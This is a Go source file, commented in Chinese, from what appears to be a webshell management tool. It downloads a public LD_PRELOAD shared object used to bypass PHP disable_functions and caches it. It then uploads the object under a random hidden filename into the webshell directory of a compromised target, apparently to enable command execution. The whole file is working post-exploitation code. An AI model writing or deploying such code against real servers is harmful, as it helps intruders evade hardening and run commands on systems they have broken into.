// bypass_asset.go 负责下载并缓存 LD_PRELOAD 所需的 .so。
// 第三方二进制不内置；按公开项目地址下载到 data-dir/tools/bypass，供建卡/批量测试复用。
package api

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"time"

	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
)

const defaultBypassSOURL = "https://raw.githubusercontent.com/yangyangwithgnu/bypass_disablefunc_via_LD_PRELOAD/master/bypass_disablefunc_x64.so"

func (s *Server) bypassAssetDir() string {
	base := strings.TrimSpace(s.opts.DataDir)
	if base == "" {
		base = os.TempDir()
	}
	return filepath.Join(base, "tools", "bypass")
}

// handlePhpBypassAssets GET /api/php-bypass/assets：列出本地 tools/bypass 下的 .so。
func (s *Server) handlePhpBypassAssets(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		methodNotAllowed(w, http.MethodGet)
		return
	}
	dir := s.bypassAssetDir()
	entries, _ := os.ReadDir(dir)
	assets := make([]map[string]any, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(strings.ToLower(e.Name()), ".so") {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		assets = append(assets, map[string]any{
			"name": e.Name(), "path": filepath.Join(dir, e.Name()), "size": info.Size(),
		})
	}
	writeJSON(w, http.StatusOK, map[string]any{"success": true, "assets": assets})
}

// handlePhpBypassPrepare POST /api/php-bypass/prepare：提前把 .so 下载到本地 tools/bypass。
func (s *Server) handlePhpBypassPrepare(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	var req struct {
		Proxy string `json:"proxy"`
		SOURL string `json:"soURL"`
		Force bool   `json:"force"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	ctx, cancel := context.WithTimeout(r.Context(), 100*time.Second)
	defer cancel()
	path, data, err := s.ensureBypassSO(ctx, req.SOURL, req.Proxy, req.Force)
	if err != nil {
		slog.Warn("bypass: 预下载 .so 失败", "err", err)
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "message": "已缓存到本地", "path": path,
		"name": filepath.Base(path), "size": len(data),
	})
}

// prepareRemoteSO 把缓存的 .so 以随机文件名上传到卡片所在目录，返回远端路径。
// transferID 由前端提供，用于在面板里显示上传进度；调用方负责按需删除。
func (s *Server) prepareRemoteSO(ctx context.Context, card *model.Card, soURL, proxy, transferID string) (string, error) {
	dir := strings.TrimSpace(card.WebshellDir)
	if dir == "" {
		var err error
		dir, err = s.engine.Files().Workspace(ctx, card)
		if err != nil || strings.TrimSpace(dir) == "" {
			return "", errors.New("无法获取目标可写目录")
		}
	}
	dir = strings.TrimRight(dir, "/\\")
	_, data, err := s.ensureBypassSO(ctx, soURL, proxy, false)
	if err != nil {
		return "", err
	}
	remote := privesc.RemoteJoin(dir, ".a"+randToken(8)+".so")
	up := s.bypassUpload(ctx, card, remote, data, transferID)
	if !up.Success {
		return "", errors.New("上传 .so 失败: " + up.Message)
	}
	return remote, nil
}

// ensureBypassSO 下载（或读缓存）LD_PRELOAD 的 .so，返回本地路径和字节。
// proxy 为空时直连；支持 127.0.0.1:10809 或 http://127.0.0.1:10809。
func (s *Server) ensureBypassSO(ctx context.Context, rawURL, proxy string, force bool) (string, []byte, error) {
	rawURL = strings.TrimSpace(rawURL)
	if rawURL == "" {
		rawURL = defaultBypassSOURL
	}
	u, err := url.Parse(rawURL)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
		return "", nil, fmt.Errorf("无效的 .so 下载地址")
	}
	name := filepath.Base(u.Path)
	if !strings.HasSuffix(strings.ToLower(name), ".so") {
		name = "bypass_disablefunc_x64.so"
	}
	base := strings.TrimSpace(s.opts.DataDir)
	if base == "" {
		base = os.TempDir()
	}
	dir := filepath.Join(base, "tools", "bypass")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return "", nil, fmt.Errorf("创建 .so 缓存目录失败: %w", err)
	}
	local := filepath.Join(dir, name)
	if !force {
		if data, rerr := os.ReadFile(local); rerr == nil && len(data) >= 4 && string(data[:4]) == "\x7fELF" {
			return local, data, nil
		}
	}

	// 先试配置的代理（如果有），失败后回退直连；避免硬编码代理不可用时
	// 整个 LD_PRELOAD 流程直接卡死。
	proxies := []string{}
	if p := strings.TrimSpace(proxy); p != "" {
		proxies = append(proxies, p)
	}
	proxies = append(proxies, "")
	var data []byte
	var lastErr error
	for i, p := range proxies {
		slog.Debug("bypass: 下载 .so", "url", rawURL, "proxy", p, "attempt", i+1)
		data, lastErr = fetchBypassSO(ctx, rawURL, p)
		if lastErr == nil {
			break
		}
	}
	if lastErr != nil {
		return "", nil, lastErr
	}
	if err := os.WriteFile(local, data, 0o644); err != nil {
		return "", nil, fmt.Errorf("写入 .so 缓存失败: %w", err)
	}
	slog.Info("bypass: .so 已缓存", "path", local, "bytes", len(data))
	return local, data, nil
}

// fetchBypassSO 用指定代理（空 = 直连）下载 .so 并校验 ELF 头。
func fetchBypassSO(ctx context.Context, rawURL, proxy string) ([]byte, error) {
	tr := &http.Transport{}
	if p := strings.TrimSpace(proxy); p != "" {
		if !strings.Contains(p, "://") {
			p = "http://" + p
		}
		if pu, perr := url.Parse(p); perr == nil {
			tr.Proxy = http.ProxyURL(pu)
		}
	}
	client := &http.Client{Transport: tr, Timeout: 45 * time.Second}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawURL, nil)
	if err != nil {
		return nil, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("下载 .so 失败: %w", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return nil, fmt.Errorf("下载 .so 失败: HTTP %d", resp.StatusCode)
	}
	data, err := io.ReadAll(io.LimitReader(resp.Body, 32<<20))
	if err != nil {
		return nil, fmt.Errorf("读取 .so 失败: %w", err)
	}
	if len(data) < 4 || string(data[:4]) != "\x7fELF" {
		return nil, errors.New("下载内容不是 ELF .so（可能被代理/登录页拦截）")
	}
	return data, nil
}
